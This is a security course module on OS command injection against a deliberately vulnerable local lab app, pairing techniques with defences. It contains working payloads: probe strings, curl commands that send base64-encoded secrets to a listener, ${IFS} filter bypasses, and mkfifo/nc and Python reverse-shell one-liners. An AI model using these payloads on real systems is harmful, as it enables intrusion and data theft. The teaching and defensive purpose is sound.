# Command Injection

Course: WEB-200 (Web Attacks with Kali Linux) · Module 11 · Level 200 (OSWA)

> **OS command injection** is the class of web bug where an application takes attacker-influenced
> input and uses it to build a command line that it then hands to an **operating-system shell** (or
> otherwise spawns a process) without keeping that input from being read as *syntax*. Because a
> shell treats characters like `;`, `|`, `&`, newline, backticks and `$(...)` as structure rather
> than data, an attacker who controls part of the command line can **end the intended command and
> start their own**. The result is arbitrary command execution on the server with the privileges of
> the web process — the highest-impact outcome in this course. This module keeps strictly to **OS
> command injection**: breaking out of a shell/exec call. That is deliberately *not* the same as
> **Server-Side Template Injection** (Module 09), where code runs inside a template engine's
> sandbox/language, even though SSTI can sometimes be chained up to OS command execution too. Here
> the sink is always a shell or `exec`-style call. The lab runs one tiny, pinned, intentionally
> vulnerable Flask "network diagnostics" app in Docker, bound to `localhost`, plus a
> learner-controlled listener container, so every technique — in-band, blind, out-of-band
> exfiltration, filter bypass, and a full reverse-shell foothold — is demonstrated on targets you
> own. Everything offensive is paired with the defence that stops it.

## Learning objectives

By the end of this module you can:

1. Explain **why** command injection happens — untrusted input concatenated into a command line
   that reaches a **shell** (`system()`, `popen()`, `subprocess(..., shell=True)`, `exec`, backticks,
   `Runtime.exec` with a shell wrapper) — and distinguish it from **argument injection** and from
   SSTI/SQLi.
2. **Detect** an injection point: identify sinks that shell out, send safe probe metacharacters, and
   confirm execution **in-band** (output returned) or **blind** (no output).
3. Use the full set of **shell separators and chaining operators** (`;`, `&&`, `||`, `|`, newline,
   `` ` `` , `$(...)`, trailing `&`) to break out of the intended command and run your own.
4. Confirm and exploit **blind** injection two ways — a **time delay** side channel and a
   **learner-controlled out-of-band (OOB)** callback — and **exfiltrate** data over the OOB channel.
5. Defeat a **naive character filter** by reasoning about shell tokenisation: quoting, variable and
   brace expansion, `${IFS}`, encoding, alternate binaries and globbing.
6. Escalate a single-command primitive into an **interactive foothold** (a reverse shell to a local
   listener), and state the concrete **detection and mitigation** controls that break the whole chain.

## Background

### Where the vulnerability lives

An application reaches for the OS shell more often than you would expect: to ping a host, resolve a
name, convert an image (`convert`/ImageMagick), generate a PDF (`wkhtmltopdf`), zip a folder (`tar`,
`zip`), send mail (`sendmail`), run `git`, or call any CLI tool that is easier to shell out to than
to re-implement. The bug appears when the *input* to that tool is built by string concatenation and
then evaluated by a shell:

```
   HTTP request                 application code                     OS
 host=127.0.0.1    ──►   cmd = "ping -c 2 " + host     ──►   /bin/sh -c "ping -c 2 127.0.0.1"
 host=127.0.0.1;id ──►   cmd = "ping -c 2 " + host     ──►   /bin/sh -c "ping -c 2 127.0.0.1;id"
                                                                      │           └── YOUR command
                                                                      └── intended command
```

The second request runs two commands. The web process never intended a second command; the **shell**
provided the semantics that made it one. That is the entire vulnerability in one line: *data crossed
into the syntax of a language (the shell), and that language has a verb for "now run this".*

### The dangerous sinks

Any API that passes a string to a shell is a candidate. A non-exhaustive map:

| Language | Shell-invoking (dangerous) | Safer, argument-array form |
|----------|----------------------------|-----------------------------|
| C        | `system()`, `popen()`      | `execve()` with an argv array |
| PHP      | `system()`, `exec()`, `shell_exec()`, `` `...` `` (backticks), `passthru()`, `proc_open()` with a shell | `escapeshellarg()` per-arg (still a shell); better: avoid shelling out |
| Python   | `os.system()`, `os.popen()`, `subprocess.*(..., shell=True)` | `subprocess.run([bin, arg1, arg2])` (no `shell=True`) |
| Node.js  | `child_process.exec()`, `execSync()` | `child_process.execFile()` / `spawn()` with an args array |
| Java     | `Runtime.exec("sh -c ...")`, any `ProcessBuilder` wrapping a shell | `ProcessBuilder(List.of(bin, arg1, arg2))` |
| Ruby     | `system("... #{x}")`, `` `...` ``, `%x{}`, `open("|cmd")` | `system(bin, arg1, arg2)` (array form) |

The pattern to hunt for is *a user-controlled value appearing inside a single string that is then
executed by a shell.*

### Shell metacharacters: your break-out toolkit

A POSIX shell parses the command line before running anything. These tokens change control flow and
are the raw material of every payload:

| Token | Name | Effect when injected into `ping -c 2 <HERE>` |
|-------|------|----------------------------------------------|
| `;`     | sequence     | run the next command unconditionally: `...2 127.0.0.1; id` |
| `&&`    | AND / on-success | run next only if the first succeeded: `...; true && id` |
| `\|\|`  | OR / on-failure  | run next only if the first failed: `... baddomain \|\| id` |
| `\|`    | pipe         | feed the first command's output to the second: `... \| id` (and stops ping's args) |
| newline | line separator | a literal `\n` (URL-encoded `%0a`) separates commands just like `;` |
| `` `cmd` `` | backtick command substitution | run `cmd`, splice its **output** into the line |
| `$(cmd)` | `$()` command substitution | modern form of backticks, nestable: `$(id)` |
| `&`     | background / list end | run the preceding command in the background and return immediately — useful to keep a reverse shell alive without blocking the HTTP response |

`&&` and `||` are especially useful when the intended command's output is *returned* to you but its
exit status matters, or when you must guarantee your command runs regardless of whether the first
one did. Command substitution (`` ` `` , `$()`) matters most in **blind** and **filtered** cases,
because it lets you build data (e.g. `$(cat /etc/hostname)`) to smuggle into an OOB request.

### In-band vs blind

```
 IN-BAND                                        BLIND
 the command's output comes back to you.        output is discarded / replaced by a canned message.
 Confirm by reading it directly:                Confirm with a side channel:
   host=127.0.0.1;id  ->  uid=...                 TIME:  host=x;sleep 8   -> response takes >8s
                                                   OOB:   host=x;curl http://listener/$(id|base64)
 Exfiltrate by printing:                        Exfiltrate over the OOB channel:
   ;cat /opt/app/secret                           ;curl http://listener/$(base64 -w0 secret)
```

- **Blind, time-based:** inject a command that sleeps. If the HTTP response is delayed by the sleep
  duration, the command ran. Use a clearly-distinguishable delay (e.g. 8 s) and a baseline request to
  rule out a naturally slow endpoint. `sleep 8`, `ping -c 8 127.0.0.1`, or `$(sleep 8)` all work.
- **Blind, out-of-band (OOB):** inject a command that makes an outbound connection to a **listener you
  control**. A received callback proves execution; putting data in the request path/body exfiltrates
  it. In this lab the listener is a container on your private Docker network, reached as the hostname
  `listener` — never an external service. On a real engagement you would use a dedicated, authorised
  collaborator host (e.g. Burp Collaborator or your own VPS) within the rules of engagement.

### Argument injection vs full command injection

These are different bugs and it is worth keeping them apart:

- **Full OS command injection** gives you a *new command*. Your input reached a **shell**, so you can
  use `;`, `|`, `$()` and friends to run anything the process can run.
- **Argument injection** happens when the app spawns a process **without a shell** (an argv array, so
  `;`/`|` are inert) *but* lets you control or add **arguments** to a fixed binary. You cannot start a
  second program, but you can abuse the flags of the one that runs. Examples: injecting `-o
  /var/www/html/shell.php` into a `curl` call to write a web shell; `--output`/`-T` into `curl` or
  `wget` to write files; `-e`/`--exec` or config flags into tools like `find`, `tar
  --checkpoint-action=exec=...`, `rsync -e`, `ssh -o ProxyCommand=...`, `zip --unzip-command`, or a
  `git` subcommand. Many of these *re-gain* command execution through the target binary's own
  features. The giveaway for argument injection is a user value that lands as a **separate token** in
  an argv array (often because the app did `cmd.split(" ")` or passed a list), and a leading `-`
  turning your data into an option. Defence differs too: for argument injection you terminate option
  parsing with `--`, validate the value's shape, and avoid binaries with dangerous "run this" flags.

### How this differs from SSTI (Module 09) and SQLi (Module 06)

All three are injection: untrusted data crossing into a language. The *language* differs. SQLi
injects into **SQL** (the sink is a database driver); SSTI injects into a **template engine's
expression language** (the sink is `render(...)`); OS command injection injects into the **shell**
(the sink is `system`/`exec`). SSTI can sometimes be escalated to OS commands, but the entry point
and methodology are template-specific, and this module stays on the shell sink.

## Technique walkthroughs

The lab app, **NetDiag**, exposes three diagnostic endpoints. `/ping` returns command output
(in-band), `/resolve` discards it (blind), and `/trace` applies a naive character blocklist before
running. The host/IP you submit is concatenated into a shell command line. All commands below target
`http://127.0.0.1:8000` — your local container.

### 1. Detecting the injection point

**What:** find inputs that look like they drive a system command (host, IP, filename, URL, email,
format, width/height, page number), then send a metacharacter that would be harmless as *data* but
meaningful as *syntax*, and look for a change.

**Why it works:** if the value is concatenated into a shell line, `;id` (or similar) ends the
intended command and starts yours; the shell runs both.

**Commands / expected output:**

```bash
# Baseline: a legitimate value behaves normally.
curl -s "http://127.0.0.1:8000/ping?host=127.0.0.1"
# ... ping statistics ...

# Probe: append a second command. If output of `id` appears, you have in-band injection.
curl -s "http://127.0.0.1:8000/ping?host=127.0.0.1;id"
# ...
# uid=1000(web) gid=1000(web) groups=1000(web)        <-- your command ran
```

Other high-signal probes (send them URL-encoded; see the tools table):

```
127.0.0.1 | id            # pipe: replaces/supplements args, runs id
127.0.0.1 && id           # runs id only if ping succeeded
nonexist || id            # runs id only if the first command failed
127.0.0.1$(id)            # command substitution spliced into the line
127.0.0.1`id`             # backtick form
127.0.0.1%0aid            # newline as a separator (great against filters)
```

> **Tip:** always keep the *original* argument valid (e.g. a real IP) when you can, so the intended
> command still parses; append your injection after it. For `&&`/`||`, remember they are conditional.

### 2. In-band execution: reading a planted secret

**What:** once a metacharacter changes the output, run real commands and read their output straight
from the HTTP response.

```bash
# What can we see?
curl -s "http://127.0.0.1:8000/ping?host=127.0.0.1;ls%20-la%20/opt/netdiag"
# Read a file the app never exposes:
curl -s "http://127.0.0.1:8000/ping?host=127.0.0.1;cat%20/opt/netdiag/flag.txt"
# ...
# CMDI-LAB{in_band_c0mmand_exec}
```

**Expected output:** the planted marker in the response body. This is the "smoking gun" screenshot
for a report: your injected `cat` returned file contents the web app was never meant to serve.

### 3. Confirming blind injection with a time delay

**What:** the `/resolve` endpoint always answers `Lookup request has been queued...` no matter what
you inject — output is discarded. Prove execution by making the command take a measurable amount of
time.

**Why it works:** the application blocks until the shell command finishes, so a `sleep` in your
injected command delays the HTTP response by exactly that long.

```bash
# Baseline timing (no sleep):
curl -s -o /dev/null -w "baseline=%{time_total}s\n" \
  "http://127.0.0.1:8000/resolve?host=localhost"
# baseline=0.05s

# Inject a sleep; the response is held for ~5s -> command executed.
curl -s -o /dev/null -w "injected=%{time_total}s\n" --get \
  --data-urlencode "host=localhost;sleep 5" "http://127.0.0.1:8000/resolve"
# injected=5.05s
```

**Expected output:** `injected` is ~5 s longer than `baseline`. Vary the sleep (3 s, 8 s) and watch
the response time track it to remove any doubt it is coincidence.

### 4. Blind exfiltration over an out-of-band channel

**What:** a time delay proves execution but returns no data. To *read* a value in a blind context,
make the injected command send the data to a listener you control.

**Why it works:** even with no output channel in the HTTP response, the server can still make
outbound connections. Command substitution builds the data; `curl` carries it in the URL path.

Start a listener in your own container (see the lab for the exact `docker compose exec` commands),
e.g. an HTTP server on `listener:9000`, then:

```bash
# base64 avoids spaces/newlines/slashes in the data breaking the URL.
curl -s -o /dev/null --get \
  --data-urlencode 'host=localhost;curl http://listener:9000/$(base64 -w0 /opt/netdiag/blind_secret.txt)' \
  "http://127.0.0.1:8000/resolve"
```

Your listener logs a request like `GET /Q01ESS1MQUJ7...fQo= HTTP/1.1`. Decode it:

```bash
echo 'Q01ESS1MQUJ7YmxpbmRfMDBiX2V4ZjFsfQo=' | base64 -d
# CMDI-LAB{blind_00b_exf1l}
```

**Expected output:** the marker appears after you base64-decode the path your listener captured. Note
the general pattern — `$(<command that produces data> | base64 -w0)` embedded in a URL — works for
any value: `hostname`, `id`, `env`, file contents, `/etc/passwd`.

### 5. Bypassing a naive character filter

**What:** the `/trace` endpoint rejects the request if the input contains any of `; & | `` $( ` ``
(and space/tab). A plain `127.0.0.1;id` is blocked. Defeat it using only allowed bytes.

**Why it works:** blocklists enumerate *known-bad* characters, but the shell offers many ways to
express the same ideas:

- **Separator without `;`/`&`/`|`:** a **newline** (`%0a`) separates commands and is rarely blocked.
- **Whitespace without a space:** `${IFS}` expands to the shell's Internal Field Separator (space/tab/
  newline), so `cat${IFS}/etc/passwd` runs `cat /etc/passwd`. Brace expansion (`{cat,/etc/passwd}`)
  also inserts argument separators without a literal space.
- **Other evasions worth knowing:** variable splicing (`c''at`, `c\at`, `ca$@t`) to dodge keyword
  blocklists; globbing (`/???/c?t /e??/passwd`) to avoid literal names; alternate binaries when one is
  blocked (`nslookup`/`dig`, `wget`/`curl`, `python`/`perl`); and encodings — URL, double-URL, or
  smuggling a payload as base64 and piping it to `sh` (`echo <b64>|base64 -d|sh`).

```bash
# Blocked:
curl -s "http://127.0.0.1:8000/trace?host=127.0.0.1;id"
# Rejected: illegal character in host.

# Bypass: newline separator (%0a) + ${IFS} instead of a space.
curl -s "http://127.0.0.1:8000/trace?host=127.0.0.1%0acat\${IFS}/opt/netdiag/filtered.txt"
# ...
# CMDI-LAB{filter_byp4ss_ifs}
```

**Expected output:** the filter marker, proving the blocklist was bypassed. The lesson for the
defender is in the next-to-last section: *blocklists of characters are the wrong control.*

### 6. From one command to an interactive foothold (reverse shell)

**What:** reading files and sleeping is a proof of concept. For a real foothold you want an
interactive shell. Have the injected command connect **back** to your listener and attach a shell to
that socket (a **reverse shell**, which beats a bind shell because it dials out through egress rather
than needing an inbound port open on the target).

**Why it works:** your single-command primitive is enough to launch a long-lived process that opens a
socket to `listener:4444` and wires `/bin/bash` to it. Backgrounding it with a trailing `&` lets the
HTTP request return while the shell keeps running.

Start a TCP listener in your container (`nc -lvnp 4444`), then inject a Python reverse shell (Python
is reliably present in this image; see the lab for a copy-paste payload). On catching the connection:

```
$ nc -lvnp 4444
Listening on 0.0.0.0 4444
Connection received on 172.19.0.2 ...
web@<container>:/app$ id
uid=1000(web) gid=1000(web) groups=1000(web)
web@<container>:/app$ cat /opt/netdiag/shell_flag.txt
CMDI-LAB{interactive_f00thold}
```

**Expected output:** an interactive prompt from the container and the final marker. From here a real
engagement would enumerate for privilege escalation, pivoting, and persistence — all out of scope for
this module, but this is the point at which command injection becomes a full compromise.

> **Shell reliability note:** reverse-shell one-liners are environment-specific. If `bash -i >& /dev/
> tcp/...` fails (no bash `/dev/tcp`, or no bash), fall back to the Python payload, a `mkfifo`+`nc`
> pipe (`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc listener 4444 >/tmp/f`), or `nc -e`
> where supported. Always upgrade to a PTY (`python3 -c 'import pty;pty.spawn("/bin/bash")'`) for a
> usable session.

## Tools reference

| Tool | Role in this module | Key flags | One-line example |
|------|--------------------|-----------|------------------|
| `curl` | send requests; also the payload (OOB/exfil) | `--get`, `--data-urlencode`, `-s`, `-o`, `-w "%{time_total}"`, `-m` | `curl -s --get --data-urlencode 'host=x;id' http://127.0.0.1:8000/ping` |
| Burp Suite / ZAP | see and edit exact request bytes; Repeater for iterating payloads; Intruder to fuzz separators | Repeater, Intruder, Decoder | send `/ping?host=` to Repeater and swap payloads |
| `nc` (netcat) | catch reverse shells; quick bind/connect tests | `-l -v -n -p <port>` | `nc -lvnp 4444` |
| `python3 -m http.server` | OOB callback / exfil catcher | `<port>` | `python3 -m http.server 9000` |
| `base64` | encode exfil data so it survives a URL | `-w0` (no wrapping), `-d` (decode) | `base64 -w0 /opt/netdiag/blind_secret.txt` |
| `sleep` / `ping -c N` | time-based blind confirmation | `sleep <sec>` | `host=x;sleep 8` |
| `ffuf` / Burp Intruder | fuzz which inputs/separators trigger a change | wordlist of metachar payloads | fuzz `host=FUZZ` with a command-injection list |

> **URL-encoding matters.** `;` `&` `|` space `` ` `` newline and `$` must usually be encoded in a
> query string (`%3B %26 %7C %20 %60 %0a %24`). The cleanest approach is `curl --get
> --data-urlencode 'host=<raw payload>'`, which encodes for you, or edit the raw request in Burp.

## Common pitfalls

- **Forgetting to URL-encode (or over-encoding).** An un-encoded `&` is read as a *parameter*
  separator by the web server, not the shell — your payload silently truncates. Use
  `--data-urlencode` or Burp.
- **Testing only `;`.** The intended command may consume your input as an argument so that `;` lands
  in the wrong place, or `;` may be filtered. Rotate through `|`, `&&`, `||`, newline (`%0a`), `$()`
  and backticks before concluding there is no injection.
- **Assuming in-band when it is blind.** No output does **not** mean no execution. Confirm with
  `sleep` or an OOB callback before moving on.
- **Blind confirmation false positives.** A slow endpoint can mimic a time delay. Always compare to a
  baseline and scale the sleep to see the response time track it.
- **Exfil data breaking the channel.** Raw file contents contain spaces, slashes and newlines that
  corrupt a URL or get filtered. `base64 -w0` first, decode on your side.
- **Reverse shell that blocks the response and dies.** If you don't background the connect-back (`&`)
  or if the HTTP request times out and the app kills the child, the shell drops. Background it, and/or
  use a short request timeout and reconnect logic.
- **Confusing argument injection with command injection.** If `;`/`|` do nothing but you can inject a
  leading-`-` option, you are likely in an argv array (no shell). Switch tactics to abusing the
  target binary's flags, and test with `--` to see if option parsing is terminated.
- **Mistaking this for SSTI.** `{{7*7}}` returning `49` is SSTI (Module 09), not command injection;
  the sink and payloads are different.

## Detection and mitigation

Command injection is almost entirely *preventable in design*. Controls, from most to least effective:

**1. Don't invoke a shell — and ideally don't spawn a process at all.**
- Prefer a **native library/API** over shelling out: resolve DNS with the language's resolver, make
  HTTP requests with an HTTP client, manipulate images with a binding, create archives with a library.
  No shell, no shell injection.
- When you must run an external program, use the **argument-array / no-shell** form so the OS receives
  an argv vector and no shell parses metacharacters: Python `subprocess.run([bin, arg], shell=False)`,
  Node `execFile`/`spawn`, Java `ProcessBuilder(List.of(...))`, Ruby/`PHP` array or `proc_open` with an
  explicit argv — never string concatenation into `system`/`exec`/backticks. This neutralises `;`,
  `|`, `$()`, etc., because they are passed as literal argument bytes.
- If a shell is truly unavoidable, escape each argument with the platform helper (`escapeshellarg`,
  `shlex.quote`) — but treat this as a last resort; it is easy to get wrong.

**2. Validate input against a strict allowlist, by shape and by value.**
- Constrain the input to exactly what the feature needs: an IPv4/IPv6 address or a hostname that
  matches a strict regex (`^[A-Za-z0-9.-]{1,253}$`), an enum of permitted options, an integer range.
- **Allowlist, don't blocklist.** Enumerating bad characters (as the lab's `/trace` endpoint does) is
  a losing game — `${IFS}`, newlines, encodings and alternate syntax defeat it. Reject anything that
  is not explicitly allowed.
- Also guard against **argument injection**: reject values beginning with `-`, or pass `--` before
  user-controlled operands to end option parsing, and avoid binaries whose flags can run code.

**3. Run with least privilege and limit blast radius.**
- The web process should run as an **unprivileged, dedicated user** (the lab's `web` user), not root.
- Containerise with a **read-only filesystem**, dropped Linux capabilities, `no-new-privileges`, and a
  **seccomp** profile; this limits what a successful injection can do and makes reverse shells and
  tampering harder.

**4. Egress filtering.**
- Blind OOB exfiltration and reverse shells depend on **outbound** connectivity. **Default-deny egress**
  from app servers (allow only the specific hosts/ports the app legitimately needs) breaks the OOB and
  reverse-shell steps even when the injection itself succeeds, and turns blocked outbound attempts into
  a high-fidelity alert.

**5. Detection — process, network and log telemetry.**
- **Process ancestry is the strongest signal.** The web server or interpreter should not normally be
  the **parent of a shell** or of `curl`/`wget`/`nc`/`bash`/`python -c`/`id`/`whoami`. Alert on a web
  process (`php-fpm`, `python`, `node`, `java`, `nginx`, `apache2`) spawning `/bin/sh -c`, or on those
  shells launching network tools. Map to MITRE ATT&CK **T1059** (Command and Scripting Interpreter)
  and **T1203**/**T1190** (exploitation of a public-facing application); EDR/auditd (`execve`),
  Sysmon-for-Linux (process-create), and Falco rules all catch this.
- **WAF / request inspection:** flag shell metacharacters and known command tokens in parameters
  (`;id`, `$(`, `` ` `` , `%0a`, `${IFS}`, `nc -e`, `/dev/tcp/`). Useful as defence-in-depth, but it is
  bypassable — never your only control.
- **Network:** unexpected outbound connections from app servers (DNS/HTTP to unknown hosts, raw TCP to
  high ports) and callbacks to collaborator-style hosts.
- **Logs:** spikes in error/timeout on a diagnostic endpoint, requests whose parameters carry
  metacharacters, and response-time outliers consistent with `sleep`-based blind probing.

## Key takeaways

- OS command injection happens when user input crosses into the **syntax of a shell**; the fix is to
  stop handing user data to a shell at all (native APIs, or argv arrays with `shell=False`).
- Learn the **separators** (`;`, `&&`, `||`, `|`, newline, `` ` `` , `$()`, `&`) cold — rotating
  through them is how you both find and exploit the bug.
- **No output is not no execution.** Confirm **blind** injection with a **time delay**, then read data
  via a **learner-controlled OOB** channel (base64 the data into a URL to a listener you own).
- **Blocklists of characters fail**: `${IFS}`, newlines, globbing, alternate binaries and encodings
  bypass them. Only **allowlisting** input (and not shelling out) is reliable.
- A single-command primitive escalates to a **reverse-shell foothold**; **least privilege** and
  **default-deny egress** sharply limit the damage and generate the alerts that catch it.
- **Argument injection ≠ command injection**: when there is no shell, you abuse a fixed binary's
  flags instead — a distinct bug with distinct defences (`--`, value validation, safe binaries).

## Further reading

- OWASP, *Command Injection* and the *OS Command Injection Defense Cheat Sheet* —
  <https://owasp.org/www-community/attacks/Command_Injection> ·
  <https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html>
- OWASP WSTG, *Testing for Command Injection* (WSTG-INPV-12) —
  <https://owasp.org/www-project-web-security-testing-guide/>
- CWE-78: *Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')*
  — <https://cwe.mitre.org/data/definitions/78.html> (and CWE-88 for argument injection).
- MITRE ATT&CK — T1059 *Command and Scripting Interpreter*, T1190 *Exploit Public-Facing Application*
  — <https://attack.mitre.org/techniques/T1059/>
- Python docs, *subprocess — Security Considerations* (`shell=True` warning) and `shlex.quote` —
  <https://docs.python.org/3/library/subprocess.html#security-considerations>
- GTFOBins — binaries whose features grant command execution / file write, useful for argument
  injection and filter-bypass reasoning — <https://gtfobins.github.io/>
